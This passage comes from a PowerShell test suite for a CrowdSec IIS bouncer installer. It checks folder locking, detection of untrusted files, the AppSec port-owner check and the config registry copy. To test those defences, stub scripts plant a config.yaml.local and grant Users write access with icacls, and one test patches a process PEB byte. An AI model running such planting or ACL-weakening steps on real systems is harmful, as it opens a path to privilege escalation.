    Add-Rule "$cs\data" 'S-1-5-32-545' 'WriteData'; Add-UserWrite "$cs\data\crowdsec.db"
    $f = @(Get-UntrustedItem $cs $true); & $runFix $f; $f += @(Get-UntrustedItem $cs $true); & $runFix $f[-1]
    $got += (& $names $f), (& $names (Get-UntrustedItem $cs $true)), (& $canWrite "$cs\data\crowdsec.db")
    if (($got -join ';') -eq ',\config,\hub,\plugins;;1;1;0;3;0;;;1;1;0;\data,\data\crowdsec.db;;1') { 'ok   a CrowdSec service with its own account gets through, and no command takes its data folder away from it' }
    else { $fail++; "FAIL CrowdSec service under its own account (found, left, writes db, log, config; commands, users write, lock again, found, writes db, log, hub; found in data, left, writes db): $($got -join ';')" }
    # The same for what it owns, with the account as Windows gives it for a local one; an account Windows does not know is said, without a command.
    New-CrowdsecTree "$tmp\own"
    $cs = "$tmp\own"; $script:startName = if ($env:USERDOMAIN -eq [Environment]::MachineName) { ".\$env:USERNAME" } else { [Security.Principal.WindowsIdentity]::GetCurrent().Name }
    $got = & { . ([scriptblock]::Create($fns['Get-UntrustedItem'].Extent.Text)); & $names (Get-UntrustedItem $cs $false); $script:startName = 'NOPE\x'; Get-UntrustedItem $cs $false }
    if (@($got).Count -eq 2 -and $got[0] -eq ',\config,\hub,\plugins' -and $got[1] -match 'cannot be checked: .*NOPE\\x' -and $got[1] -notmatch 'icacls|Delete') { 'ok   Get-UntrustedItem takes the service''s account for a trusted one in its data folder only' }
    else { $fail++; "FAIL Get-UntrustedItem with the service's account: $($got -join ';')" }
    Remove-Item function:Get-CimInstance
    foreach ($d in $links) { if (Test-Path -LiteralPath "\\?\$tmp\cs\$d") { [IO.Directory]::Delete("\\?\$tmp\cs\$d") } }  # a recursive delete stops at a junction without elevation
    [IO.Directory]::Delete("\\?\$tmp", $true)
}
# Lock, scan, then cscli or crowdsec; whatever -NoHubTask or a planted config say. The scan again right before each call.
$hubText = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.ExpandableStringExpressionAst] -and $n.Value -match 'function Stop-WithEvent' }, $true))[0].Value
$hubAst = [System.Management.Automation.Language.Parser]::ParseInput(($hubText -replace '\$\{function:[\w-]+\}', '' -replace '`(.)', '$1'), [ref]$null, [ref]$null)
$got = foreach ($s in @('install', $ast, '^& \$CmdExe .*Cscli|ProcessStartInfo \$Cscli'), @('uninstall', $uAst, '^& \$CmdExe .*Cscli'), @('hub', $hubAst, "^& '\`$(Cscli|Crowdsec)'")) {
    $c = @($s[1].FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true) | Sort-Object { $_.Extent.StartOffset })
    $at = { param($rx) @($c | Where-Object { $_.Extent.Text -match $rx } | ForEach-Object { $_.Extent.StartOffset }) }
    $lock = @(& $at '^Lock-CrowdsecFolder')[0]; $scan = & $at '^(Assert-CrowdsecFile|Get-UntrustedItem(?!.* -LogFolder))'; $run = & $at $s[2]
    $prev = 0; $each = $run.Count -and -not @($run | Where-Object { $r = $_; $p = $prev; $prev = $r; -not @($scan | Where-Object { $_ -gt $p -and $_ -lt $r }) })
    "$($s[0]) $($null -ne $lock -and $lock -lt @($scan | Where-Object { $_ -gt $lock })[0] -and @($scan | Where-Object { $_ -gt $lock })[0] -lt $run[0]) $each $($run.Count)"
}
$lockIf = @($top | Where-Object { $_.Extent.Text -match '^if \(\$locked\) \{ Lock-CrowdsecFolder \$CrowdsecRoot \}' })
if (($got -join ',') -eq 'install True True 3,uninstall True True 2,hub True True 4' -and $lockIf.Count -eq 1 -and $iText -match '(?m)^\$locked = -not \$KeepCrowdsecAcl\r?$') { 'ok   all three scripts lock and scan CrowdSec''s folder before cscli or crowdsec, and scan again before each call' }
else { $fail++; "FAIL lock, scan, run (script, lock and scan first, scan before each, calls): $($got -join ',')" }
# Who listens on the AppSec port: only the running CrowdSec service may get the key. A stopped service has PID 0, as have some rows.
if ($fns['Get-AppsecListener'] -and $fns['Get-LocalAddress']) {
    $lsIf = $top | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -eq '$foreign' }
    $lsSet = @($top | Where-Object { $_.Extent.Text -match '^\$foreign = ' })
    $AppsecUrl = 'http://127.0.0.1:7422/'
    $got = foreach ($c in @('crowdsec', 'http://127.0.0.1:7422/', 42, '127.0.0.1=42', $false), @('localhost', 'http://localhost:7422/', 42, '127.0.0.1=42', $false), @('all addresses', 'http://127.0.0.1:7422/', 42, '::=42', $false),
        @('nothing', 'http://127.0.0.1:7422/', 42, '', $false), @('other process', 'http://127.0.0.1:7422/', 42, '127.0.0.1=7', $false), @('beside crowdsec', 'http://localhost:7422/', 42, '127.0.0.1=42 ::1=7', $false),
        @('crowdsec stopped', 'http://127.0.0.1:7422/', 0, '127.0.0.1=7', $false), @('PID 0', 'http://127.0.0.1:7422/', 0, '127.0.0.1=0', $false), @('http.sys', 'http://127.0.0.1:7422/', 42, '127.0.0.1=4', $false),
        @('no service', 'http://127.0.0.1:7422/', $null, '0.0.0.0=7', $false), @('another address', 'http://127.0.0.1:7422/', 42, '10.0.0.5=7', $false), @('own LAN address', 'http://10.0.0.5:7422/', 42, '10.0.0.5=7', $false),
        @('another server', 'http://192.0.2.1:7422/', 42, '0.0.0.0=7', $false), @('https', 'https://127.0.0.1:7422/', 42, '127.0.0.1=7', $false), @('bound, not listening', 'http://127.0.0.1:7422/', 42, '127.0.0.1=7=Bound', $false),
        @('a connection', 'http://127.0.0.1:7422/', 42, '127.0.0.1=7=Established', $false), @('accepted', 'http://127.0.0.1:7422/', 42, '127.0.0.1=7', $true)) {
        $AppsecUrl = $c[1]; $AllowOtherAppsecProcess = $c[4]
        $r = & {
            function Get-NetIPAddress { [pscustomobject]@{ IPAddress = '10.0.0.5' } }
            function Get-NetTCPConnection { param($LocalPort, $ErrorAction) if (-not $c[3]) { Write-Error 'none' -Category ObjectNotFound -ErrorAction Stop }
                if ($LocalPort -eq 7422) { foreach ($x in $c[3] -split ' ') { $a, $p, $s = "$x=Listen" -split '='; [pscustomobject]@{ State = @($s)[0]; LocalAddress = $a; OwningProcess = [uint32]$p } } } }
            function Get-CimInstance { param($c0, $Filter) if ($Filter -eq "Name='crowdsec'") { if ($null -ne $c[2]) { [pscustomobject]@{ ProcessId = [uint32]$c[2] } } } else { [pscustomobject]@{ Name = 'squat.exe' } } }
            function Invoke-CimMethod { [pscustomobject]@{ Domain = 'D'; User = 'joe' } }
            try { . ([scriptblock]::Create($lsSet[0].Extent.Text)); . ([scriptblock]::Create($lsIf[0].Extent.Text)); 'goes on' }
            catch { if ("$_" -match 'PID 7 \(squat\.exe, account D\\joe\).*-AllowOtherAppsecProcess') { 'stops' } elseif ("$_" -match 'PID [04] \(') { 'stops' } else { "$_" } }
        }
        "$($c[0])=$r"
    }
    $want = 'crowdsec=goes on,localhost=goes on,all addresses=goes on,nothing=goes on,other process=stops,beside crowdsec=stops,crowdsec stopped=stops,PID 0=stops,http.sys=stops,no service=stops,another address=goes on,own LAN address=stops,another server=goes on,https=goes on,bound, not listening=stops,a connection=goes on,accepted=goes on'
    if (($got -join ',') -eq $want -and $lsIf.Count -eq 2 -and $lsIf[0].Extent.EndOffset -lt $txStart -and $lsIf[1].Extent.StartOffset -gt $tx.Extent.EndOffset -and $lsIf[1].Extent.EndOffset -lt $iText.IndexOf('$code = Get-AppsecStatus') -and
        $lsIf[1].Extent.Text -match 'exit 3\s*\}$' -and $lsSet[1].Extent.Text -ceq $lsSet[0].Extent.Text) { 'ok   install.ps1 stops for a process other than CrowdSec on the AppSec port, before anything changes and before it sends the key' }
    else { $fail++; "FAIL install.ps1 AppSec listener check: $($got -join ',')" }
    # And with the real cmdlets: this process holds a port, then nothing does.
    $AllowOtherAppsecProcess = $false
    $l = New-Object Net.Sockets.TcpListener ([Net.IPAddress]::Loopback, 0); $l.Start(); $u = "http://127.0.0.1:$($l.LocalEndpoint.Port)/"
    $got = @(Get-AppsecListener $u); $l.Stop(); $none = @(Get-AppsecListener $u)
    if ($got.Count -eq 1 -and $got[0] -like "PID $PID (*\$env:USERNAME)" -and -not $none) { 'ok   Get-AppsecListener names a real listener with its account' } else { $fail++; "FAIL Get-AppsecListener on a real port: '$($got -join ',')', closed: '$($none -join ',')'" }
}
# appsec_routines comes from CrowdSec's acquisition files, which are only read; nothing when it cannot be told.
if ($fns['Get-AppsecRoutine'] -and $fns['Get-CrowdsecSetting']) {
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "aq-$([guid]::NewGuid())"
    New-Item -ItemType Directory "$tmp\d" | Out-Null
    $CrowdsecConfig = "$tmp\config.yaml"; $CrowdsecRoot = $tmp
    $cfgText = "common:`r`n  log_dir: D:\Logs\`r`nconfig_paths:`r`n  data_dir:  C:\Program Files\x\  # c`r`n  hub_dir: `"$($tmp.Replace('\', '\\'))\\hub\\`"`r`ncrowdsec_service:`r`n  acquisition_path:  $tmp\acquis.yaml`r`n  #acquisition_dir: x`r`ndb_config:`r`n  password: s3cr3t`r`n"
    [IO.File]::WriteAllText($CrowdsecConfig, $cfgText)
    $src = "---`r`nsource: appsec`r`nlisten_addr: 127.0.0.1:7422`r`nappsec_config: a`r`nlabels:`r`n  type: appsec`r`n"
    $iis = "source: file`r`nfilenames:`r`n - c:\x.log`r`nroutines: 9`r`n"
    $got = foreach ($c in @('none set', "$iis$src"), @('set', "$iis${src}routines: 16  # c`r`n"), @('LF, quoted, any address', ("source: `"appsec`"`nlisten_addr: '0.0.0.0:7422'`nroutines: 4`n")), @('zero', "${src}routines: 0"), @('too many', "${src}routines: 5000"),
        @('default address', "source: appsec`r`nroutines: 3"), @('other port', $src.Replace(':7422', ':17422')), @('two', "$src$src"), @('two ports', "${src}routines: 5`r`n$($src.Replace('7422', '7423'))routines: 6"),
        @('socket only', "source: appsec`r`nlisten_socket: x`r`nroutines: 3"), @('commented', $src.Replace('source:', '#source:')), @('not a number', "${src}routines: many"), @('no appsec', $iis), @('no file', $null)) {
        if ($null -eq $c[1]) { Remove-Item "$tmp\acquis.yaml" } else { [IO.File]::WriteAllText("$tmp\acquis.yaml", $c[1]) }
        "$($c[0])=$(Get-AppsecRoutine 7422)"
    }
    # config.yaml.local wins, and an acquisition folder counts too.
    [IO.File]::WriteAllText("$CrowdsecConfig.local", "crowdsec_service:`n  acquisition_dir: $tmp/d/`n"); [IO.File]::WriteAllText("$tmp\d\a.yaml", "${src}routines: 12")
    $got += "folder=$(Get-AppsecRoutine 7422)"
    $mvIf = $top | Where-Object { $_.Extent.Text -match '^(\$moved = |if \(\$moved\))' }
    $mv = foreach ($m in $mvIf) { . ([scriptblock]::Create($m.Extent.Text)) 3>&1 }
    $mvOk = "$mv" -match 'outside .*: C:\\Program Files\\x \(data_dir\), D:\\Logs \(log_dir\)\. '
    $same = [IO.File]::ReadAllText($CrowdsecConfig) -ceq $cfgText
    Remove-Item -LiteralPath $tmp -Recurse -Force
    if (($got -join ',') -eq 'none set=1,set=16,LF, quoted, any address=4,zero=1,too many=1024,default address=3,other port=,two=,two ports=5,socket only=,commented=,not a number=,no appsec=,no file=,folder=12' -and $mvOk -and $same) { 'ok   install.ps1 reads the routines of the AppSec source, and names CrowdSec folders it does not check' }
    else { $fail++; "FAIL Get-AppsecRoutine: $($got -join ','); moved folders: $mv" }
    # Into a kept config only when it has none, a hand-set 0 stays, and -Enforce and routines are one write. Nothing to change: not written.
    $edIf = $tx.Body.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '-not $text' -and $n.Extent.Text -match '\$edited' }, $true)
    $got = foreach ($c in @($false, 8, "api_key: k`r`nlog_only: true"), @($false, 8, "api_key: k`r`nAppsec_Routines: 0`r`n"), @($false, 0, "api_key: k`r`n"), @($true, 8, "api_key: k`r`nlog_only: true`r`n"), @($true, 0, "api_key: k`r`nlog_only: true`r`n")) {
        & { $Enforce = $c[0]; $routines = $c[1]; $prevText = $c[2]; $text = $null; $configTouched = $false; $utf8 = New-Object Text.UTF8Encoding $false; $script:wrote = 'not written'
            function Write-ConfigFile([string]$Path, [byte[]]$Bytes) { $script:wrote = $utf8.GetString($Bytes) -replace '\r\n', '/' }
            if ($edIf) { . ([scriptblock]::Create($edIf.Extent.Text)) }; "$script:wrote $configTouched" } }
    if (($got -join ',') -ceq 'api_key: k/log_only: true/appsec_routines: 8/ True,not written False,not written False,api_key: k/log_only: false/appsec_routines: 8/ True,api_key: k/log_only: false/ True') { 'ok   install.ps1 adds appsec_routines to a kept config that has none' }
    else { $fail++; "FAIL install.ps1 kept config edit: $($got -join ',')" }
    $rtIf = $top | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -eq '-not $routines -and -not [int]$set' }
    $rtSet = $top | Where-Object { $_.Extent.Text -match '^\$(set|want|raise) = ' } | ForEach-Object { $_.Extent.Text }
    $got = foreach ($c in @('unknown', 0, 'appsec_routines: 0'), @('remote, set by hand', 0, 'appsec_routines: 16'), @('one', 1, 'appsec_routines: 1'), @('enough', 64, 'appsec_routines: 64'), @('config above', 8, 'appsec_routines: 64'), @('shared by pools', 64, 'appsec_routines: 16'), @('off, one', 1, 'appsec_routines: 0'), @('off, many', 64, 'appsec_routines: 0')) {
        $routines = $c[1]; $after = $c[2]
        $o = . ([scriptblock]::Create((@($rtSet) + $rtIf.Extent.Text) -join "`n")) 3>&1 6>&1 | Out-String -Width 4096
        "$($c[0])=$(if ($o -match 'is off.*AppSec has (\d+) routine\(s\).*Set it to \1(, or better)?') { "off $($Matches[1])$($Matches[2])" } elseif ($o -match 'is off') { 'off' } elseif ($o -match 'only \d+ routine\(s\)') { 'above' } elseif ($o -match 'only \d+ request') { 'low' } elseif ($o -match '4 app pools share') { 'shared' } else { $o.Trim() })" }
    if (($got -join ',') -eq 'unknown=off,remote, set by hand=,one=low,enough=,config above=above,shared by pools=shared,off, one=off 1, or better,off, many=off 64') { 'ok   install.ps1 warns when appsec_routines protects little or nothing' } else { $fail++; "FAIL install.ps1 routines warning: $($got -join ',')" }
}
# The registry copy of the config: exact bytes, its ACL from the first moment, the previous one back on rollback. HKCU stands in for HKLM.
if ($fns['Set-ConfigCopy'] -and $fns['Get-ConfigCopy'] -and $fns['Get-CopySecurity']) {
    $CopyHive = 'CurrentUser'; $CopyKey = "Software\cs-iis-bouncer-test-$([guid]::NewGuid())"
    $ids = @((Get-CopySecurity).GetAccessRules($true, $true, [Security.Principal.SecurityIdentifier]) | ForEach-Object { "$($_.IdentityReference.Value) $($_.RegistryRights)" }) -join ','
    $spec = (Get-CopySecurity).AreAccessRulesProtected -and $ids -eq 'S-1-5-18 FullControl,S-1-5-32-544 FullControl,S-1-5-32-568 ReadKey'
    & {
        # Only an elevated token may give the key to Administrators: here the current user stands in for them.
        . ([scriptblock]::Create($fns['Get-CopySecurity'].Extent.Text.Replace('S-1-5-32-544', $me)))
        $one = [byte[]](0xEF, 0xBB, 0xBF, 0, 13, 10); $none = Get-ConfigCopy
        Set-ConfigCopy $one
        $k = [Microsoft.Win32.RegistryKey]::OpenBaseKey('CurrentUser', 'Registry64').OpenSubKey($CopyKey)
        $script:got = @([int]($null -eq $none), "$($k.GetValueKind('Config'))", ((Get-ConfigCopy) -join ' '), "$($k.GetAccessControl('Access').AreAccessRulesProtected) $(@($k.GetAccessControl('Access').GetAccessRules($true, $true, [Security.Principal.SecurityIdentifier]) | ForEach-Object { "$($_.IdentityReference.Value.Replace($me, 'ME')) $($_.RegistryRights)" } | Sort-Object) -join ',')")
        $k.Dispose()
        $prev = Get-ConfigCopy; Set-ConfigCopy ([byte[]](1)); $script:got += (Get-ConfigCopy) -join ' '; Set-ConfigCopy $prev; $script:got += (Get-ConfigCopy) -join ' '
        # uninstall.ps1's removal, with the key there and gone.
        $rm = $evIf.ElseClause.Find({ param($n) $n -is [System.Management.Automation.Language.TryStatementAst] -and $n.Extent.Text -match 'DeleteSubKeyTree\(\$CopyKey' }, $true)
        $left = @(); foreach ($i in 1, 2) { if ($rm) { . ([scriptblock]::Create($rm.Extent.Text)) } }
        $script:got += "$($left.Count) $([int]($null -eq (Get-ConfigCopy)))"
        Set-ConfigCopy $one; Set-ConfigCopy $null; $script:got += [int]($null -eq (Get-ConfigCopy))
    }
    if ($spec -and ($got -join ';') -eq '1;Binary;239 187 191 0 13 10;True ME FullControl,S-1-5-18 FullControl,S-1-5-32-568 ReadKey;1;239 187 191 0 13 10;0 1;1') { 'ok   the config copy holds the exact bytes with its own ACL, and rollback and uninstall undo it' }
    else { $fail++; "FAIL config copy: ACL '$ids', $($got -join ';')" }
    # After the file is in place and checked, before IIS is touched; the rollback only once the IIS config is back.
    $st = @($tx.Body.Statements | ForEach-Object { $_.Extent.Text })
    $w = [array]::IndexOf($st, 'Set-ConfigCopy ([IO.File]::ReadAllBytes($ConfigPath))')
    if ($w -gt 1 -and $st[$w - 1] -eq '$copyTouched = $true' -and $st[$w - 2] -eq '$prevCopy = Get-ConfigCopy' -and $w -gt [array]::IndexOf($st, 'Set-LockedAcl $ConfigPath') -and
        $st[$w - 3] -match '^if \(\$bad\) \{ throw ' -and $w -lt [array]::IndexOf($st, 'Invoke-AppCmd add backup $Backup') -and $tx.Finally.Extent.Text -match 'if \(\$copyTouched -and \$configRestored\) \{\s*try \{ Set-ConfigCopy \$prevCopy \}') { 'ok   install.ps1 writes the copy after the config is valid and in place and before IIS changes' }
    else { $fail++; 'FAIL install.ps1 must write the config copy right after the checks of the written file, before the IIS backup, and restore it in the rollback' }
}
# WebSocket: one warning that names the sites, only when the role service is installed, and nothing is changed.
if ($fns['Get-WebSocketSite']) {
    $got = foreach ($mods in @('StaticFileModule', 'WebSocketModule'), @('StaticFileModule')) {
        $sm = [pscustomobject]@{ Sites = 'Shop', 'Blog', 'Broken' | ForEach-Object { [pscustomobject]@{ Name = $_ } } }
        $glob = [pscustomobject]@{}; $glob | Add-Member ScriptMethod GetSection { param($n) $x = [pscustomobject]@{}; $x | Add-Member ScriptMethod GetCollection { foreach ($m in $mods) { @{ name = $m } } }; $x }
        $sm | Add-Member ScriptMethod GetApplicationHostConfiguration { $glob }
        $sm | Add-Member ScriptMethod GetWebConfiguration { param($n) if ($n -eq 'Broken') { throw 'x' }; $x = [pscustomobject]@{ n = $n }; $x | Add-Member ScriptMethod GetSection { param($s) @{ enabled = $this.n -ne 'Blog' } }; $x }
        "[$(@(Get-WebSocketSite $sm) -join ',')]"
    }
    if (($got -join '') -eq '[Shop,Broken][]' -and $iText.IndexOf('/section:system.webServer/webSocket /enabled:False /commit:apphost") }') -lt 0 -and $iText -match 'Write-Warning "WebSocket is enabled for: [^\r\n]*/section:system\.webServer/webSocket /enabled:False /commit:apphost"') { 'ok   install.ps1 names the sites that accept WebSocket connections' }
    else { $fail++; "FAIL Get-WebSocketSite (role service there, not there): $($got -join '')" }
}
# install.ps1 refuses them only when cscli would run with them: to create the key, or daily. Else it names them and reads nothing there.
$csFn = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Assert-CrowdsecFile' }, $true)
$csIf = $top | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item2.Extent.Text -eq '{ Assert-CrowdsecFile }' }
$got = if ($csFn -and $csIf) { . ([scriptblock]::Create($csFn.Extent.Text)); foreach ($c in @('x', $false, '', $true), @('x', $true, '', $false), @('x', $true, 'k', $false), @('x', $true, '', $true), @('', $false, '', $false)) {
    & { function Get-UntrustedItem { $c[0] | Where-Object { $_ } }
        $NoHubTask = $c[1]; $ApiKeyFile = $c[2]; $haveConfig = $c[3]; try { $w = . ([scriptblock]::Create($csIf.Extent.Text)) 3>&1; "$(if ($planted) { 'planted ' })$($w -match '\n  x\n')" } catch { 'threw' } } } }
$readers = @($top | Where-Object { $_.Extent.Text -match '^\$(moved|routines) = ' -and $_.Extent.Text -match '-not \$planted' })
if (($got -join ',') -eq 'threw,threw,planted True,planted True,' -and $readers.Count -eq 2 -and $csIf.Extent.EndOffset -lt $firstChange) { 'ok   install.ps1 refuses untrusted files in CrowdSec''s folders before anything changes' }
else { $fail++; "FAIL install.ps1 must refuse untrusted files in CrowdSec's folders when it will run cscli: $($got -join '')" }
# A finding on the log folder is only a warning, whatever the switches say.
$lgSt = @($top | Where-Object { $_.Extent.Text -match '^(\$LogHelp = |\$bad = .* -LogFolder |if \(\$bad\) \{ Write-Warning "[^\r\n]*log folder)' })
$got = foreach ($c in 'x', 'throw', $null) { & { function Get-UntrustedItem { if ($c -eq 'throw') { throw 'y' }; $c }
    try { $w = @(foreach ($s in $lgSt) { . ([scriptblock]::Create($s.Extent.Text)) 3>&1 }); "$($w.Count) $("$w" -match '\n  [xy]\n')" } catch { 'threw' } } }
if ($lgSt.Count -eq 3 -and ($got -join ',') -eq '1 True,1 True,0 False' -and $lgSt[2].Extent.EndOffset -lt $firstChange) { 'ok   install.ps1 warns about CrowdSec''s log folder and goes on' }
else { $fail++; "FAIL install.ps1 log folder warning ($($lgSt.Count) statements; found, cannot be checked, clean): $($got -join ',')" }
# And again right before each cscli call: a config planted to skip the first refusal, or a file added since.
$addIf = $tx.Body.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '$ApiKeyFile' }, $true)
$undoIf = $tx.Finally.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '$bouncerAdded -and $configRestored' }, $true)
$tmp = Join-Path ([IO.Path]::GetTempPath()) "ck-$([guid]::NewGuid())"
New-Item -ItemType Directory $tmp | Out-Null
Set-Content "$tmp\cscli.cmd" -Encoding Ascii '@echo ran>>"%~dp0ran"', '@echo k3y'
$got = foreach ($c in 'x', $null) { foreach ($blk in $addIf, $undoIf) {
    & { function Get-UntrustedItem { $c }; $Cscli = "$tmp\cscli.cmd"; $ApiKeyFile = ''; $key = ''; $bouncerAdded = $configRestored = $true; $failed = @()
        try { . ([scriptblock]::Create($blk.Extent.Text)); $r = "$($failed.Count)" } catch { $r = 'threw' }
        "$r $(Test-Path "$tmp\ran") $key".Trim(); Remove-Item "$tmp\ran" -ErrorAction SilentlyContinue } } }
Remove-Item -LiteralPath $tmp -Recurse
if (($got -join ',') -eq 'threw False,1 False,0 True k3y,0 True' -and $iText -match '\(Test-Path \$Cscli\) -and -not \(Get-UntrustedItem \$CrowdsecRoot \$locked\)\)') { 'ok   install.ps1 checks CrowdSec''s folders again right before it runs cscli' }
else { $fail++; "FAIL install.ps1 cscli calls (untrusted: add, delete; clean: add, delete): $($got -join ',')" }
# The hub script itself, against stand-ins for cscli, crowdsec, the service and the event log. cscli writes to stderr, as the real one.
$hubStr = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.ExpandableStringExpressionAst] -and $n.Value -match 'function Stop-WithEvent' }, $true))
if ($hubStr.Count -ne 1) { $fail++; 'FAIL install.ps1: hub script text not found' }
else {
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "hub $([guid]::NewGuid())"
    New-Item -ItemType Directory $tmp | Out-Null
    Set-Content "$tmp\cscli.cmd" -Encoding Ascii '@echo level=info 1>&2', '@if "%2"=="update" if "%HUBNEW%"=="plant" copy "%~dp0planted" "%~dp0cs\config\config.yaml.local" >nul & icacls "%~dp0cs\config\config.yaml.local" /grant *S-1-5-32-545:W >nul', '@if "%HUBFAIL%"=="%2" exit /b 1', '@if "%2"=="upgrade" if "%HUBNEW%"=="1" echo x>"%~dp0new"', '@if "%2"=="list" if exist "%~dp0new" echo new', '@if "%2"=="list" if not exist "%~dp0new" if "%HUBNEW%"=="avail" (echo a,"enabled,update-available",1) else (echo a,enabled,1)', '@exit /b 0'
    Set-Content "$tmp\crowdsec.cmd" -Encoding Ascii '@echo level=fatal 1>&2', '@exit /b %BADCFG%'
    New-CrowdsecTree "$tmp\cs"
    Set-Content "$tmp\planted" 'x'
    $Cscli = "$tmp\cscli.cmd"; $Crowdsec = "$tmp\crowdsec.cmd"; $CrowdsecConfig = "$tmp\cs\config\config.yaml"; $CrowdsecRoot = "$tmp\cs"
    $UntrustedHelp = $LogHelp = 'help'; $locked = $true; $hubUrl = 'http://127.0.0.1:7422/'
    # Get-UntrustedItem and Lock-CrowdsecFolder are the copies above, which take the current user for an administrator.
    Set-Content "$tmp\hub.ps1" -Encoding UTF8 (& ([scriptblock]::Create($hubStr[0].Extent.Text)))
    Set-Content "$tmp\run.ps1" -Encoding Ascii @'
param($HubFail, $HubNew, $BadCfg, $Svc)
$env:HUBFAIL = $HubFail; $env:HUBNEW = $HubNew; $env:BADCFG = $BadCfg; $global:mode = $Svc
$ErrorActionPreference = 'Stop'  # a host that sets it: the hub script must still survive native stderr
if ($Svc -eq 'nolong') {  # a server with LongPathsEnabled 0
    Add-Type -Namespace CsbTest -Name Peb -MemberDefinition '[DllImport("ntdll.dll")] public static extern IntPtr RtlGetCurrentPeb();'
    $peb = [CsbTest.Peb]::RtlGetCurrentPeb(); [Runtime.InteropServices.Marshal]::WriteByte($peb, 3, [byte]([Runtime.InteropServices.Marshal]::ReadByte($peb, 3) -band 0x7F))
}
Add-Type -AssemblyName System.ServiceProcess
$global:st = [ServiceProcess.ServiceControllerStatus]'Running'
$global:svcObj = New-Object psobject
$svcObj | Add-Member ScriptProperty Status { $global:st }
$svcObj | Add-Member ScriptMethod Stop { [Console]::WriteLine('STOP'); if ($global:mode -ne 'hang') { $global:st = [ServiceProcess.ServiceControllerStatus]'Stopped' } }
$svcObj | Add-Member ScriptMethod WaitForStatus { param($s, $t) if ("$global:st" -ne $s) { [Console]::WriteLine("WAITED $($t.TotalSeconds)"); throw 'timeout' } }
$svcObj | Add-Member ScriptMethod Start { [Console]::WriteLine('START'); if ($global:mode -ne 'dead') { $global:st = [ServiceProcess.ServiceControllerStatus]'Running' } }
function Get-Service { $global:svcObj }
function Get-CimInstance { param($c, $Filter) if ($Filter -eq "Name='crowdsec'") { [pscustomobject]@{ ProcessId = 4242; StartName = 'LocalSystem' } } else { [pscustomobject]@{ Name = 'x.exe' } } }
function Invoke-CimMethod { }
function Get-NetTCPConnection { param($LocalPort, $ErrorAction) $global:polls++
    if ($global:mode -eq 'silent' -or $global:polls -lt 20) { Write-Error 'none' -Category ObjectNotFound -ErrorAction Stop }
    [pscustomobject]@{ State = 'Listen'; LocalAddress = '127.0.0.1'; OwningProcess = $(if ($global:mode -eq 'squat') { 7 } else { 4242 }) } }
function Stop-Process { param($Id, [switch]$Force) [Console]::WriteLine("KILL $Id"); $global:st = [ServiceProcess.ServiceControllerStatus]'Stopped' }
function Start-Sleep { }
function Write-EventLog { param($LogName, $Source, $EventId, $EntryType, $Message) if ($Message.Length -gt 31800) { throw 'too long' }; [Console]::WriteLine("EVENT $EventId $EntryType $(($Message -split ' ')[3..5] -join ' ')") }
. "$PSScriptRoot\hub.ps1"
exit $LASTEXITCODE
'@
    $hubCases = @(
        @('no change, folder open to users until now', 'none 0 0 ok', '0 EVENT 1005 Warning any user could'),
        @('no change', 'none 0 0 ok', '0'),
        @('log folder is a link', 'none 0 0 ok', '0 EVENT 1005 Warning others than Administrators,'),
        @('new rules', 'none 1 0 ok', '0 STOP START EVENT 1005 Information CrowdSec was restarted'),
        @('stop hangs', 'none 1 0 hang', '0 STOP WAITED 60 KILL 4242 START EVENT 1005 Information CrowdSec was restarted'),
        @('does not start', 'none 1 0 dead', '1 STOP START EVENT 1005 Error CrowdSec did not'),
        @('another process takes the AppSec port', 'none 1 0 squat', '1 STOP START EVENT 1005 Error CrowdSec was restarted,'),
        @('AppSec does not listen', 'none 1 0 silent', '1 STOP START EVENT 1005 Error CrowdSec was restarted,'),
        @('no egress', 'update 0 0 ok', '1 EVENT 1005 Error cscli hub update'),
        @('upgrade fails', 'upgrade 0 0 ok', '1 EVENT 1005 Error cscli hub upgrade'),
        @('list fails', 'list 0 0 ok', '1 EVENT 1005 Error cscli hub list'),
        @('bad config, no change', 'none 0 1 ok', '1 EVENT 1005 Error crowdsec -t rejects'),
        @('bad config, new rules', 'none 1 1 ok', '1 EVENT 1005 Error crowdsec -t rejects'),
        @('a user''s file with a path over 260 characters', 'none 1 0 nolong', '1 EVENT 1005 Error skipped, because others'),
        @('a user adds config.yaml.local during the update', 'none plant 0 ok', '1 EVENT 1005 Error skipped, because others'),
        @('a user''s config.yaml.local is there', 'none 1 0 ok', '1 EVENT 1005 Error skipped, because others'),
        @('it lets hundreds of accounts write', 'none 1 0 ok', '1 EVENT 1005 Error skipped, because others'))
    foreach ($c in $hubCases) {
        Remove-Item "$tmp\new" -ErrorAction SilentlyContinue
        [IO.File]::WriteAllText("$tmp\hub-loaded.txt", "a,enabled,1`r`n")  # CrowdSec runs the rules that are there
        if ($c[0] -like 'it lets hundreds*') {  # the message would be longer than an event can be
            $long = Get-Acl -LiteralPath "$tmp\cs\config\config.yaml.local"
            foreach ($n in 1..600) { $long.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]"S-1-5-21-1111111111-2222222222-3333333333-$(100000 + $n)", 'WriteData', 'Allow'))) }
            Set-Acl -LiteralPath "$tmp\cs\config\config.yaml.local" $long
        }
        $longFile = "\\?\$tmp\cs\config\$('z' * 240).yaml"
        if ($c[1] -like '*nolong') { [IO.File]::WriteAllText($longFile, 'x'); icacls $longFile /grant '*S-1-5-32-545:(M)' | Out-Null }
        if ($c[0] -like 'log folder*') { [IO.Directory]::Delete("$tmp\cs\log"); cmd /c "mklink /J `"$tmp\cs\log`" `"$tmp\cs\bouncers`"" | Out-Null }
        $a = $c[1] -split ' '
        # As the task runs it: Windows PowerShell -File.
